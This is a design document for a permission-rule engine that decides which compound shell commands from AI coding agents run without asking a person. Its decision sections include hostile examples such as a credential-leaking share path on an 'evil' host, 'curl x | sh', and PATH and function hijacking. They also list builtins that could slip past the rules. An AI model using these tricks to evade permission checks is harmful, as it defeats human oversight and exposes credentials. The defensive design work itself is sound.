# Design

## Context

`agents-permission-rules` reads a command as simple or compound. A simple one is matched by rules, and a compound one is allowed only by a rule that names its whole text (`names_whole`). This change lets rules allow a compound command part by part, and reads the command in Codex's wrapper on Windows.

It lets commands run that a person was asked about before. So **the first aim is that nothing is allowed that the rules wouldn't allow part by part**, and every doubt below ends with a person.

What was looked at:

- the 88 commands in `rules/tests/fixtures/captured-commands.json`, and the ACP captures of Claude, Codex, Copilot, and Antigravity;
- the source of codex-acp 2.12.0 and of the Rust crate `shlex` 2.0.1;
- bash 5.3, zsh, PowerShell 7.7 on Linux, and Git 2.53, each run on harmless examples;
- Microsoft's documents for `cmd` and for Windows PowerShell 5.1, neither of which could be run here;
- on Windows 10.0.26300, with no agent (task 5.2, 2027-01-01): `cmd /c`, PowerShell 5.1.26100 and 7.6.11, and Git Bash 5.3.15, each run on harmless examples. What was found there is marked *(run on Windows)*;
- the source of MSYS2's runtime 3.5.7, of which Git Bash's is a build, for how it starts a program and reads a path.

What is from documents or memory only is marked *(not run)*. No decision to allow rests on one of those alone.

## Goals / Non-Goals

**Goals:** the proposal's "What Changes" and its four decisions.

**Non-goals:** the proposal's "Out of scope"; a shell parser; following links; guarding against an agent program that is itself hostile ("What the rules guard against", decision 9 of `agents-permission-rules`).

## Decisions

### 1. The shell is a closed type, and the agent's program names it

```rust
/// Which shell runs a request's command, as far as the agent's own program says.
pub enum Shell { PowerShell, Bash, Unknown }

/// What the caller knows of the shell, one of `Facts`.
pub enum ShellSaid {
    /// The agent is Codex, whose wrapper says it, if the text has one.
    ByCodexsWrapper,
    /// The agent's program named the tool that runs the command.
    ByTheTool(Shell),
}
```

The crate takes the wrapper off itself, so that the client and the server can't read one in two ways. The caller says only that the agent is Codex.

| From | Shell |
| --- | --- |
| Codex's wrapper, when it is taken off (decision 2) | `PowerShell` |
| Claude (`Pinned::Claude`), when the request's call names the tool `PowerShell` in `_meta.claudeCode.toolName` | `PowerShell` |
| Claude, when it names `Bash` | `Bash` |
| Everything else | `Unknown` |

**Checked in the captures.** All 21 of Claude's permission requests come after a `tool_call` with their `toolCallId`. That call, or an update of it, names the tool each time. The request itself never does. No call changes its tool's name in any capture. Of the 21, 4 are for `Bash` and 2 for `PowerShell`.

**Can the model word it?** It picks the tool, not the text. The adapter writes the name of the tool that runs. An MCP tool's name there starts with `mcp__`. The title and `description` are the model's words and are never looked at.

**What can go wrong:**

- *The call is missing, came later, or was lost:* `HeardCall` has no tool, and the shell is `Unknown`. Most such requests are a person's already (`HeardCall.doubt`).
- *A later update names another tool:* today's `hear_call` keeps the first name and marks the call as doubtful, so no rule allows it. That stays, and gets a test for `Bash` and then `PowerShell`.
- *Another agent sends Claude's field:* only `Pinned::Claude` counts.

`PowerShell` doesn't say which version, so what is allowed for it must hold in 5.1 and in 7. `Bash` stands for bash or another shell that reads as it does, since Claude may use zsh on Linux. It is used for two things, both on a Windows host only: `/c/…` (decision 4), and a `\` in double quotes (decision 3).

*Rejected:* inferring the shell from the host or the command's text (`Get-` at the start), which the model chooses. A `.shell` field for filters: nobody asked for it, and the request's format can gain it later.

### 2. Codex's wrapper

**How Codex quotes, and why one reading is certain.** Codex joins the argument list that it runs with the crate `shlex`. Its `join` is one fixed function from a list to a text. All 32 wrapped commands in the captures, split as POSIX words and joined again by that algorithm, give the same bytes. So:

> Split the text by POSIX quoting, join the words again as `shlex` does, and go on only when the result is the text, byte for byte.

A text that passes is what Codex writes for that list and for no other. The join is written in `brindle-rules` (about 40 lines, no new dependency) and tested against the 32 captures. A later Codex that quotes in another way fails the comparison, and a person is asked.

No request holds the argument list itself. `rawInput` is `{command, cwd}` with a text in `command`.

**What is accepted**, all of it:

1. The agent is Codex (`Pinned::Codex`).
2. The session's directory is a Windows one.
3. The words are exactly `[program, "-Command", text]` or `[program, "-NoProfile", "-Command", text]`, in these letters.
4. The program is `C:\Program Files\PowerShell\7\pwsh.exe`, in any case of letters.
5. The text has more than spaces in it, and its first character after them isn't a `-`. `-Command -` reads the commands from standard input.

**Why the whole path.** Codex's shell tool has a parameter that the model fills in, "Shell binary to launch. Defaults to the user's default shell" (found in the 2.12.0 binary). So `C:\w\pwsh.exe` may be a program that the agent wrote. An ordinary account can't write below `C:\Program Files`.

**Refused, so a person is asked:** `-EncodedCommand`, `-File`, `-ExecutionPolicy`, `-c`, and every other switch or order; `powershell.exe`; PowerShell from the Store; and `bash.exe -lc`. In the captures `C:\Windows\system32\bash.exe` is one of those, which is WSL: another file system, with other paths. None of them was captured in a permission request. `powershell.exe` is one more entry in a closed list once it is.

**Why Codex only, and not any agent with such a text.** The text has one reading because Codex made it from a list. Another agent hands its text to a shell, and `cmd` reads `"…\pwsh.exe" -Command 'a && b'` as two commands, since `'` quotes nothing there.

**On Linux** codex-acp takes `bash -lc` off before it asks, so those commands already reach the rules bare. A script that it can't take off cleanly arrives still quoted, and isn't simple. See "Risks" for what that hides.

**What a rule sees**, with *sent* for the text as it came and *inner* for the text in the wrapper:

| | `allow` | `deny` and `ask` |
| --- | --- | --- |
| `.command` | inner. A rule that names the whole of *sent* goes on allowing it | each of inner, sent, the same two of the earlier call, and every part |
| `.title` | no answer, as for a part (decision 6) | as sent |
| `.rawInput` | no answer | as sent, and beside inner its `.command` is inner too (decision 6) |
| `.directory` | as sent | as sent |

- `deny` and `ask` never see less than today, since *sent* stays among what they are tried on.
- **`runs` on *sent*** is in doubt only for a rule about the wrapper's own program (`runs("pwsh")`), and else No. *Sent* is no simple command, so `runs` was in doubt on it, and one `deny runs("git push")` would have gone on asking about every command of Codex's. What the wrapper holds is *inner*, which the same rule is tried on beside it: a Yes there denies, and a doubt there asks. When a wrapper can't be taken off, `runs` is in doubt as today.
- The check for Brindle's own files looks at sent, at inner, and at each part.
- **The editor's "exact command" is inner:** `.command == "Get-Content notes.txt" and .directory == …`. It is shorter, says what runs, and goes on holding when Codex's wrapper changes.
- **The row, the call's line, and the log keep the text as sent.** The rule's filled-in name is inner, because 80 characters of `"C:\Program Files\…` name nothing. The server's answer to `AGENT_RULE_TRY` carries it in a new optional field (decision 9), so that the client doesn't read wrappers.

**What becomes allowable.** Of 30 different PowerShell commands that Codex ran in the captures: 12 are simple once the wrapper is off, 5 can be divided, 7 more are simple with decision 3, and 6 stay a person's (two here-strings, two scripts with `$`, one backtick, and one `!`). That is 24 of 30, and 6 of the 7 commands in Codex's permission requests. The rules that would do it are `runs("Get-Content")`, `runs("Get-ChildItem")`, `runs("Select-Object")`, `runs("Set-Content")`, `runs("python -m unittest")`, `runs("ping")`, and `runs("cmd")`. The user has to write these, since Brindle suggests none of them with open arguments.

*Rejected:* reading the text with Windows' own rules (`CommandLineToArgvW`), which the captures contradict. A loose search for `-Command`. Unwrapping in the client as well.

### 3. A backslash on Windows

#### In PowerShell

With `Shell::PowerShell` **and** a Windows session, a `\` may stand in a word after the first, bare or in quotes. PowerShell's documents say that the backslash "isn't recognized as an escape character", and every example run here agrees.

| Attack | What was found | So |
| --- | --- | --- |
| `a\;b`, `a\"b"` | PowerShell divides at the `;` into `a\` and `b`, and the `"` opens a text | the division and the quotes are read as if the `\` were a letter |
| `"C:\a b\" x` | PowerShell 7 passes `C:\a b\` and `x`. 5.1 builds the command line without doubling the last `\`, so a native program sees one argument, `C:\a b" x` *(run on Windows)*. 7 is documented to do the same for `.bat` and `.cmd` files *(not run)* | a **quoted** word that ends in `\` isn't simple |
| `"C:\ab\" x`, `"C:\a b\\" x` | The first, with no space in it, is right in 5.1 and 7. The second is right in 5.1, and 7 keeps both `\` *(run on Windows)* | refused all the same, as above: one rule for both versions |
| `C:\a\ x`, bare | no quotes are added to it, so nothing is joined | simple |
| `\\server\share`, `\\?\C:\a`, `\\.\pipe\a`, `--to=\\server\a`, `\/server/a`, `/\server\a` | `?` is refused already. A share makes Windows log on to a server that the agent names, and it may stand after a sign, or with either divider | two dividers side by side aren't simple in any shell on Windows, as below |
| `sub\x` as the program | PowerShell looks for the module `sub` | no `\` in the first word |
| `\"` in the text as sent | It belongs to Codex's quoting, which is undone first | decision 2's comparison settles it |
| PowerShell on Linux | its own commands read `a\b` as `a/b`, and programs get `a\b` | Windows sessions only |

#### In known bash

With `Shell::Bash` **and** a Windows session, a `\` may stand in a word in **double quotes**, and only right before an ASCII letter or digit (the user, 2027-01-01). 2 of the 88 captured commands have such a path. In double quotes, bash takes a `\` for an escape only before `$`, a backtick, `"`, `\`, and a line break, none of which is a letter or a digit.

| Attack | What was found | So |
| --- | --- | --- |
| `"C:\a\1"` | bash 5.3, zsh, dash, and fish all pass `C:\a\1` (run) | simple |
| `C:\a` bare | the `\` goes: the program gets `C:a` | refused |
| `"C:\a\"`, `"a\" b"` | the `\` takes the closing quote into the text, so the word goes on | refused: what follows a `\` has to be a letter or a digit. So no word ends in one |
| `"\\server\a"`, `"a\\b"` | bash makes one `\` of two, so the program gets another text than the rule saw | refused, as above |
| `"a\$b"`, ``"a\`b"`` | an escape | refused, as above, and by the alphabet |
| `"C:\.git"`, `"a\_b"`, `"a\-b"` | bash keeps the `\` here too | refused all the same: letters and digits are what the user decided |
| `'C:\a'` in single quotes | every character stands for itself, so it is as safe | refused: no captured command of bash has one, and a second form is one more to attack |
| A native Windows program | MSYS2's runtime writes the command line (`winf.cc`, read): an argument with a space or a quote stands in quotes, a `\` is doubled only before a `"` or at the argument's end, and every other one is left alone. Windows' own reading undoes just that. `"C:\a\b"` arrives unchanged *(run on Windows)* | the program gets the text that the rule saw. Our word has no `"` and doesn't end in `\` |
| The same, and the runtime's change of Unix paths | `C:\a`, `\a\b`, and `x\y` are copied as they are (`msys2_path_conv.cc`, read). `/c\w` starts with a `/` and is converted | `/c\w` isn't the drive `C:` (decision 4) |
| `'/\HOST/share/x'`, `"/\HOST/share/x"` | a native program gets `//HOST/share/x`, and `cygpath -w` makes `\\HOST\share\x` of it *(run on Windows, in single quotes)*. So it is a share, though the `\` stands before a letter. Bare, bash takes the `\` away | refused in any quotes, in double quotes by the two dividers alone (below) |
| A `.bat` or `.cmd` file | `cmd` reads the line again, and `"C:\a\b"` arrives unchanged *(run on Windows, with a `.bat`)* | nothing new |
| An MSYS program (`ls`, `grep`) | `printf` gets `"C:\a\b"` unchanged *(run on Windows)*. It reads `C:\a` as a Windows path (`path.cc`, read) | the same text again |
| `printf "\x72\x6d" \| sh`, `echo -e "\n"`, `grep "\bx"` | the program reads the `\` in its own way, after the shell | the rule's author left the arguments of `printf` and `sh` open. The text is still the one that the rule saw |
| How the whole text reaches `bash.exe` | Claude's program starts it by a Windows command line, whose rules are as above. Its captures have such a path, and `ls` found the file | nothing that is new with a `\` |
| On Linux | `"a\b"` is a name with a `\` in it | Windows sessions only |

In `Unknown` nobody knows, so there every `\` stays refused.

#### Two dividers side by side, on Windows

`Get-Content //evil/share/x` has no `\`, was simple, and would make Windows sign in to `evil` with the user's credentials. For Claude a rule `runs("Get-Content")` allowed it before this change, and taking Codex's wrapper off allowed it for Codex too (the security review). So **on a Windows host, in every shell, a word with two dividers side by side, in any mix of `/` and `\`, isn't simple**, wherever they stand: `//evil/x`, `//evil\x`, `-Path://evil/x`, and `a//b`. This takes away something that a rule allowed for Claude, which is meant.

What each makes of them *(run on Windows, with the computer's own name for `HOST`)*:

| Written | `Get-Content` in 5.1 and 7 | Git Bash | `type` in `cmd` |
| --- | --- | --- | --- |
| `//HOST/share/x` | kept: a share | a share, by `cygpath -w` | a syntax error, as for any `/` |
| `-Path://HOST/share/x` | kept: a share | not run | the same |
| `/\HOST/share/x` | `C:\HOST\share\x`, a local path | in quotes a share. Bare, the `\` goes | the same |
| `a//b` | a local path | not run | the same |

These are the paths that the programs named in their messages. **They don't prove that Windows looked for another computer, or signed in to one**: that is from its documents, and *not run*. So two of the forms are refused in PowerShell without need, `/\HOST` and `a//b`. One rule for every shell is simpler, and what another program makes of them isn't known.

- **A URL stays simple.** The `//` right after a scheme doesn't count. A scheme is two ASCII letters or more and a `:`, and starts the word or follows a `=` (`https://a`, `--url=https://a`). One letter is a drive, and `-Path:` doesn't start with a letter.
- **`file:` is no scheme here**, since `file://evil/x` names another computer's share.
- **What it costs:** `cmd //c dir`, Git Bash's way to write a switch for a Windows program (1 of the 88 captured commands, in no permission request), and a URL in the middle of a quoted text (`git commit -m "see https://a"`) wait for a person on Windows.
- **On Linux** `//a` is a path of this host, and nothing changes. A rule's own words may have two dividers, since a rule is read before its host is known.

#### What looks inside words

Where a word may hold `\`, whatever looks inside words has to divide at it too, for both shells: `names_program`, `parts`, and `program_name` in `command.rs`. Else `runs("rm") | not` would allow `env C:\bin\rm.exe x`, or `env "C:\bin\rm.exe" x` in bash.

So does what a suggestion takes away. `cargo test` with short arguments is offered with "no paths", and its filter looked for a `/`. It looks for a `\` as well now.

### 4. One form for paths, for comparison only

`path.rs` already reads both dividers, either case of a drive's letter and of ASCII names, and refuses streams, devices, and short names. What was missing:

- **`/c/a/b` in Git Bash.** With `Shell::Bash` and a Windows session, `/x/NAME…`, where `x` is one letter, is the drive `X:`. `/c/Windows` arrives as `C:/Windows` at a native program and at a `.bat`, and unchanged at an MSYS one, which reads it as the same place *(run on Windows)*. Claude's captures have `cd /c/Users/… && python -m unittest 2>&1`.
- **The words that `runs` compares.** They were compared as written only.

| Written | On a Windows session | On a Linux session |
| --- | --- | --- |
| `C:\a\b`, `C:/a/b`, `c:\A\b` | one place | doubtful, as today |
| `/c/a/b` | `C:/a/b` in known bash, else doubtful | the directory `/c/a/b` |
| `/mnt/c/a` (WSL) | doubtful: in Git Bash and for Windows programs it is another place | the directory `/mnt/c/a`, and never `C:\a` |
| `/tmp/a`, `/usr/a` (Git Bash's own mounts) | doubtful | that directory |
| `/c` alone | doubtful: it is also a switch | that directory |
| `/c\a`, `/c/a\b` | doubtful, in known bash too: with a `\` in it, MSYS2's runtime takes the path for a Windows one, and that is `\c\a` on the current drive (`path.cc`, read) | the directory `/c\a` |
| `\a`, `C:a`, `\\?\C:\a`, `a\..\b`, `PROGRA~1` | doubtful, as today | as today |

**Where it applies:**

| Place | Compared |
| --- | --- |
| `cd DIR`, `.directory` in `runs`, a worktree | in one form |
| `inside(DIR)` and the paths of a request | as `path.rs` does today. A request for files names no shell, so `/c/…` stays doubtful there |
| The words in `runs("…")` | in one form, as below |
| Brindle's own files | in one form, and read towards yes: `/c/…` and `/c/` are the drive whatever the shell. `/c` alone isn't, or every `cmd /c …` would be a person's |
| `mentions("…")` | both ways, as below |
| `==`, `!=`, `contains`, `startswith`, `endswith` | **as written** |

**A rule's own texts.** `==` and `contains` mean what they say. A filter is jq, and a comparison that quietly folds `\` would also change `.title == "a\\b"`. `.paths[] == "C:/w/a"` therefore doesn't match `C:\w\a`. `docs/permission-rules.md` says so, and names `inside`.

*`runs`*, on a Windows session, takes two words for one when they are written the same, when both are whole paths with a drive that `path::is_same` finds the same, or when they differ only by `\` for `/` and neither starts with a divider nor holds a `:` or a space. A word with a space may be a text for another shell, where `\` is an escape. So `runs("python scripts/a.py")` matches `python scripts\a.py`. No file's name on Windows holds a `\`, so the two can't be two files. Switches (`/c`) and URLs are left out by the last condition. A rule's text may hold `\` in the words where PowerShell's commands may. On another host a `\` is a part of a name, and words are one only as they are written.

Two words that may be one in the widest reading, and aren't by the rule above, leave `runs` in doubt: in other letters, as `/c/…` in any shell, or where one starts with a divider or holds a `:` or a space. A plain No there would let `runs("python scripts/a.py") | not` allow `python Scripts\a.py`.

*`mentions`* gains a second look with `/` for `\` in both texts. In a `deny` or an `ask` either look is enough, so it matches no less than today. In an `allow`, two looks that differ are in doubt.

Every change here can only turn a No into a Yes or a doubt for a `deny` or an `ask`. A property test holds that (task 2.4).

*Rejected:* giving filters a normalized `.command` or `.paths`, which would change what existing filters say and hide what runs. Resolving paths on the disk.

### 5. The division

`parts(text, shell)` in the new, pure `rules/src/parts.rs` gives `Option<Parts>`. It goes through the text once:

1. **Bounds:** more than 8 KiB, or more than 16 parts, isn't divided. The longest captured division has 3 parts.
2. **Signs:** `&&`, `||`, `|`, `;`, and `\n`, the longest first. `2>&1` is known before `&` is looked at.
3. **Each part** has to pass `simple_words`, with today's alphabet.
4. **No part** starts with a word of the lists below, and no line ends in a `,`.

**Why splitting the raw text can't cut a text in quotes.** `simple_words` refuses an unclosed quote and any sign inside quotes. So at each sign every quote before it is closed, or its part is refused, and then all of it is. By induction the signs found are those that the shells see.

Each sign, and what was found:

| Written | bash, zsh | PowerShell | `cmd` *(not run, but where it says so)* | So |
| --- | --- | --- | --- | --- |
| `a && b`, `a \|\| b` | as expected | 7: as expected. 5.1: `&&` is a syntax error, and nothing runs *(run on Windows)* | as expected | divided |
| `a \| b` | as expected | as expected | as expected | divided |
| `a; b` | two commands | two | **one command**: `echo one; echo two` prints `one; echo two` *(run on Windows)* | divided, with a second reading |
| a line break | two | two | **only the first line runs**, and the rest is dropped, with `\n` and with `\r\n` *(run on Windows)* | divided, with the same second reading |
| `a x,\nb` | two | **one command**, `a x, b` (run). In `a x,\nb\nc` that is the first two lines and not the third, which is neither reading | not known | a part that ends in `,` before a line break refuses |
| `\r\n` | **the `\r` stays in the word before it**: `echo a\r\n` prints `a\r` | two | only the first line, as above | any `\r` refuses |
| `a & b`, `a &` | runs `a` in the background | the same | two commands | refuses |
| `\|&`, `&>`, `&&&`, `\|\|\|`, `;;` | a sign of its own, or an error | an error | not known | each leaves a single `&` or an empty part, which refuses |
| `a 2>&1 && b`, `a 2>&1 \| b` | `2>&1` belongs to `a` | the same | the same | taken at the end of any part |
| `a 2>&1 b` | the redirection is taken out of the middle | the same | the same | refuses, as today |
| `a &&`, `\| a`, `a \|` | an error, or goes on in the next line | the same | not known | an empty part refuses |
| `a &&\nb`, a blank line, a last line break | differs: PowerShell reads `a\n\| b` as a pipe, and bash as an error | | | an empty part refuses |

**The second reading.** A text with `;` or a line break also counts as the text with a space in their place and without a `2>&1` before them, divided at the other signs. Both readings have to be allowed. A line break ends the text for `cmd` *(run on Windows)*, though Microsoft's documents don't say so. Nothing rests on it: `cmd` runs the first line, all lines, or one joined command, and the rules allow each. In `cmd` the `;` itself may stay in the text that the program gets (`echo` prints it), and the second reading has a space there. That changes only the end of a word, and no rule's words end in a `;`.

The second reading stays when the shell is known to be PowerShell or bash. No capture needs it gone: of the two captured Codex commands with a `;` and no other trouble, `runs("Get-Content")` and `runs("Set-Content")` allow both readings. It costs only rules that name a part exactly.

**Words that refuse a part**, in any case of letters. `cmd` ends the name of a command of its own at a sign, and takes an `@` before it: `@set x`, `set/p x`, `cd..`. So a first word counts by itself, by what is before its first sign, and by what is after its last `/` without the end of a program's name (`subst.exe`), each without an `@` at the start.

- *A shell's language* (bash, zsh, fish, PowerShell's `about_Reserved_Words`, and `cmd`), as the first word: `if then else elif elseif fi case esac for foreach select while until do done in function time coproc repeat noglob nocorrect and or not begin process end clean switch try catch finally trap return exit throw break continue param dynamicparam filter class enum data using workflow parallel sequence inlinescript configuration rem goto call`, and a `-` alone, which is a word of zsh's.
- *What changes the shell for later parts*, as the first word of any part **but the last**: `. source eval exec builtin command export alias unalias abbr set unset setenv unsetenv setopt unsetopt shopt enable disable emulate zmodload autoload typeset declare local readonly integer float read mapfile readarray vared let hash rehash umask ulimit prompt path doskey setlocal endlocal subst assoc ftype pathext getopts wait sched private nameref limit unlimit zparseopts getln functions unfunction unhash fish_add_path __fish_macos_set_env shift zformat zstyle zregexparse strftime zstat zselect zgetattr pcre_match sysopen sysread sysseek syswrite compgen`, and PowerShell's `Enter-PSHostProcess Remove-Alias Set-Alias sal New-Alias nal Import-Alias ipal Set-Variable sv New-Variable nv Set-Item si Import-Module ipmo New-Module nmo Remove-Module rmo Import-PSSession ipsn Enter-PSSession etsn New-PSDrive ndr mount Add-Type Update-TypeData Invoke-Expression iex`. `printf` and `print` count when an option has a `v` in it, which sets a variable (run: `printf -v PATH …` in bash, and `print -rv PATH …` in zsh). `test` and `[` count with a `-t`: zsh takes the word after it for a sum, and `test -t PATH=3` sets the `PATH` (run). `shift PATH=3` does the same there (run). `getopts a PATH -a` makes the `PATH` the directory `a` in bash, zsh, and dash (run). The words from `getopts` to `__fish_macos_set_env` came from a walk through every builtin that bash, zsh, fish, and PowerShell 7 list. That walk missed some: the security review found `test -t`, `print -rv`, `zformat`, and `compgen -V`, and a second look at zsh's builtins and modules, each run with `x=3` or `x` for an argument, found `shift` and the rest after it.
- *A variable set:* a first word with `=` in it, as in `PATH=./x`, in any part.
- *PowerShell's other drives:* any word with `env:`, `function:`, `alias:`, `variable:`, or `::` in it, in any part but the last. `Set-Content function:cargo x` makes a function that the next part runs.

The second list is stricter than the proposal's first text, which left such parts to their rules. Alone, `export PATH=./x` did nothing, because the shell ended with it. In front of `cargo test` it chooses the program. A rule that allows each alone says nothing about the two together, so a person is asked. The list can't be whole, and `docs/permission-rules.md` says so.

*Rejected:* a real shell parser (`tree-sitter-bash` and the like). It reads one shell, and the shell is mostly unknown. A list of programs that may stand together. Dividing at a single `&`.

### 6. Deciding

`request.act()` stays as it is. `CommandForm::Compound` gains the parts:

```rust
pub enum CommandForm { Simple, Joined(Joined), Compound }
/// At least two parts, and the second reading when there is one.
pub struct Joined { parts: Vec<Part>, as_one: Vec<Part> }
struct Part { text: Value, needs: Needs, runs_in: RunsIn }
enum Needs { Rule, RuleWithOpenArguments /* after a `|` */, Nothing(Free) }
enum Free { Cd, CutsOutput }
enum RunsIn { AsSent, There(Value), Either(Value), Unknown }
```

The texts are held as JSON values, since a filter's outputs borrow those.

**`allow`:**

1. A simple command is matched as today.
2. Else a rule that names the whole text, sent or inner, allows it as today, and alone.
3. Else, for a joined command, each part that `Needs` a rule takes the first `allow` rule that matches it in strict mode. All parts of both readings need one.

At least one rule takes part by construction: a free `cd` has a part after it, and a free `tail` has one before it. The verdict is `Allow { rule, also, option }`, so that one rule is always there, with the rules each once, in the order of the parts of the first reading and then of the second.

**What an `allow` rule sees of a part:** the request with the part as `.command`, `.directory` by decision 7, and **no answer for `.title` and `.rawInput`**. Without that, `.rawInput.command | startswith("cargo test")` would match every part of `cargo test && rm -r x`, since each part's request would hold the whole text.

*Missing isn't enough.* A `null` in their place would be answered by `== null` and by `//`: `runs("x") and .rawInput.run_in_background == null` would allow a part of a request that has that field. So a look at either ends the rule with no answer, whatever is made of it, and so does a look at the request as a whole (`.[]`, `any`, `all`, and a comparison of it). Then a rule that matches a part has looked at nothing that the part alone wouldn't have shown it in the same way.

**A part after a `|` gets input that the rule's author may not have thought of.** `.command == "python"` is harmless alone, and `cat a.py | python` runs `a.py`. So a rule counts for such a part only when it leaves the arguments open. That is tried, and not read off the filter: the rule has to match the part **with one more argument** too, a word that says nothing. `names_whole` knows `.command == "…"` beside an `and` only, and would have let `.command == "python" or .command == "node"`, or `.command | . == "python"`, through. A `runs` leaves the arguments open, so its author has allowed `python a.py` already.

**`deny` and `ask`** are tried on each text (sent, inner, the earlier call's), and on each part of both readings, in lenient mode. A match anywhere counts.

*A part has to be found as it would be alone*, wherever the rule looks for it. With `.title` and `.rawInput` as sent, `deny .rawInput.command | startswith("rm")` beside `allow true` would deny `rm x` and let `ls && rm x` run, which a person was asked about before this change. So on a part, `.rawInput.command` and `.rawInput.CommandLine` are the part, and `.rawInput.cwd` is the directory that the part runs in, also where the agent left the field out. It is in doubt where that directory isn't known. What the title of a part alone would be isn't known either, so a look at it is in doubt. All the rest of the request is as sent.

New is what `runs` says for the whole text of a divided command: Yes when it is Yes for any part, No when it is plainly No for every part, and in doubt otherwise. So `deny runs("git push")` no longer leaves `cargo test && git status` in doubt, and denies `cd x && git push`. It is the answer of the function that changes, not of the rule: `contains("cd /etc") and runs("rm")` still matches `cd /etc && rm x`, which trying the parts alone would miss. A compound command that isn't divided is in doubt, as today.

**The budget** of 200,000 steps is one for all the rules of the request. Running out in a `deny` or an `ask` is a failure, so a person is asked.

**What no step pays for** is the look for Brindle's own files, which is done once as the request is read, whatever the rules are. It reads each part from each directory that the command may go to (decision 7), so the bounds on the text (16 parts, two readings, and 8 KiB) aren't enough by themselves. At most 8 directories are looked at, and with more the files are in doubt. It was 64, and then one command of 8 KiB held the core's thread for 0.18 to 0.44 s in a release build. The same commands take 1.7 to 3.9 ms now. The slowest found with 8 directories or fewer takes 74 ms: three `cd`s, in a session 40 directories deep, with another command in the call before it.

**Every way in which a rule that exists now allows more:**

| Rule | New |
| --- | --- |
| `runs("x")`, `startswith`, `contains`, `.kind == "execute"`, `true` | each part that it would allow alone |
| `runs("rm") \| not`, `mentions("rm") \| not`, `.command != "rm"`, `length < 20` | each part, one by one. The part with `rm` still fails |
| `contains("\| sh") \| not`, `(contains("secret") and contains("curl")) \| not`, `length < 20` | **what the whole wouldn't pass**: no part of `curl x \| sh` has `\| sh` in it. The linter warns of these (decision 12) |
| `.command == "ls"` | the part `ls`, but not after a `\|` |
| Any of these | Codex's commands on Windows |
| `.title`, `.rawInput`, in any form (`== null`, `//`) | nothing |
| `.directory == null` | a part that runs where the request says, and none after a `cd` to another place |
| `any(…)`, `a or b` | as their parts do. They are evaluated for one part at a time, so no answer of one part reaches another |
| A `deny` or an `ask` with `runs` | no longer holds up a joined command whose parts are plainly others |

*Rejected:* one rule for all parts (the user decided otherwise). Matching parts without the whole for `deny`, as above. A `.piped` field in the request.

### 7. `cd`, and the worktrees

**A free `cd`** is the first part, the word `cd` and exactly one argument, with `&&` after it. Its argument is a **whole** path that `path::place` finds to be `Same` or `Below`, seen from the session's directory or from one of its worktrees.

- **Whole paths only.** A relative one goes by `CDPATH` (checked: `CDPATH=/usr; cd lib` ends in `/usr/lib`), and starts wherever the agent's shell was left: Claude's shell keeps its directory between calls, and the request doesn't say so. All captured `cd`s with an argument have a whole path. So `cd src && cargo test` needs a rule for `cd src`.
- `cd`, `cd -`, `cd ~`, `cd /d C:/a`, `cd -P /w`, and `cd a b` have no whole path, or more than one argument, so they need a rule.
- `cd` beside a `|` isn't free. bash forgets it, and zsh and PowerShell may keep it (checked).

**Where the later parts run** (`RunsIn`), after a free `cd DIR`:

| Between the `cd` and the part | Directory |
| --- | --- |
| only `&&` and `\|` | `There(DIR)`: if the `cd` fails, the part doesn't run (checked in bash and PowerShell 7) |
| a `\|\|`, a `;`, or a line break | `Either`: the session's own or `DIR`. Every check has to hold for both |
| anything, with an unknown shell on Windows | `Either`: `cmd` goes to a whole path written with `/` on the same drive, and says nothing *(run on Windows)*. By its documents it needs `/d` for another drive, and then goes on where it was *(not run: that computer has one drive)* |

When `DIR` is the session's directory and the request names no other, `.directory` stays as it was sent, mostly `null`. So the rule that the editor makes for an exact command (`.directory == null and .cwd == "/w"`) goes on matching its part after `cd /w &&`.

After any other `cd`, `chdir`, `pushd`, `popd`, `Set-Location`, `sl`, `Push-Location`, or `Pop-Location`, after fish's `cdh`, `prevd`, and `nextd`, in `cmd`'s forms too (`cd..`, `cd/d`), after a drive alone (`D:`), and beside one in the same pipe, the directory is `Unknown`. For an `allow` rule a look at `.directory` then has no answer, and `runs` is in doubt where it would be Yes. For a part that is plainly another command it stays No, as it is today for one in another directory. *Missing isn't enough* here either: the editor's own rule for an exact command has `.directory == null`, and would have allowed `cd /etc && make` beside `runs("cd")`. A rule for the `cd` and one that doesn't go by the directory can still allow all of it, as decision 1 of the proposal says.

For a `deny` and an `ask`, each part is tried in the request's own directory too, whatever `RunsIn` says. So `deny runs("rm")` denies `cd /etc && rm x`, where a doubt about the directory would only ask. Where the directory is `Unknown`, each part is tried that way as well, and a look at `.directory` is in doubt: `deny .directory == "/etc"` asks about `cd /etc && make`.

**A `cd` does take a path apart**, and what is left of it may pass a `deny` that the whole path wouldn't. Before this change a person was asked about every such command, so two things bring the path back (the security review):

- *A directory is plain for rules.* `.directory` and `.cwd` have no divider at the end and none twice, so `deny .directory == "/w/secret"` finds `cd /w/secret/ && ls` and `cd /w//secret && ls`. It is the same for the directory that a request names itself: no captured request has one in another form, and Codex's `/w/secret/` would pass the rule too. Both fields are plain, so `.directory == .cwd` goes on holding. `.rawInput.cwd` stays as the agent wrote it. A root keeps its divider, and a share its first two. A rule that writes the divider at the end itself matches no directory, which the document says.
- *`mentions` sees relative paths from where they are read.* A `deny mentions("config/prod.env")` finds `cd /w/config && cat prod.env`. Each word of a simple command, or of a part, that may be a relative path (also in a list, after a `=`, and right after an option's letters) is joined to the directory that it runs in, with `.` and `..` taken off. The rule's word has to reach from the directory into the path. What stands in the directory alone isn't said by the command, or a rule about `rm` would match everything that runs in `/w/rm-tools`. So only a word with a divider in it can be found this way.

| `mentions` of | In | With | |
| --- | --- | --- | --- |
| `config/prod.env` | `/w/config`, by a `cd` or by the request | `cat prod.env`, `cat ./prod.env`, `x --file=prod.env` | found |
| `config/` | the same | `cat prod.env` | found: any file there is one of it |
| `w/config` | the same | `cat prod.env` | not found: the directory alone. `rm -r .` is found |
| `config/prod.env` | the session's own directory, `/w/config` | `cat prod.env` | found |
| `config/` | the same | `git status`, `cat prod.env` | not found, or the rule would be about all that the session does |
| `/etc` | `/w` | `ls etc` | not found: that `/` isn't the root |
| `config/prod.env` | a directory that isn't known | `cat prod.env` | in doubt: an end of the word is how the path starts |
| `config/prod.env` | the same | `cat x`, `git status` | not found |
| `config/` | the same | `cat x` | in doubt |
| `config` | the same | anything | not found |

An `allow` rule that goes by `mentions(…) | not` gets no answer where this look finds the word or is in doubt, as it does where only the other divider finds it.

What is still passed: `==` compares as written (decision 4), so a directory in other letters or with the other divider on Windows, or one with a `.` in it that the request names, isn't the one that the rule says.

**A command's own directory** (the user, 2027-01-01): `runs` takes a `.directory` for the session's when it is at or below a worktree, by the same test as `cd`: no hidden name below the worktree. Codex names it beside the command, and never writes `cd`. A hidden name below the session's own directory still counts, as today.

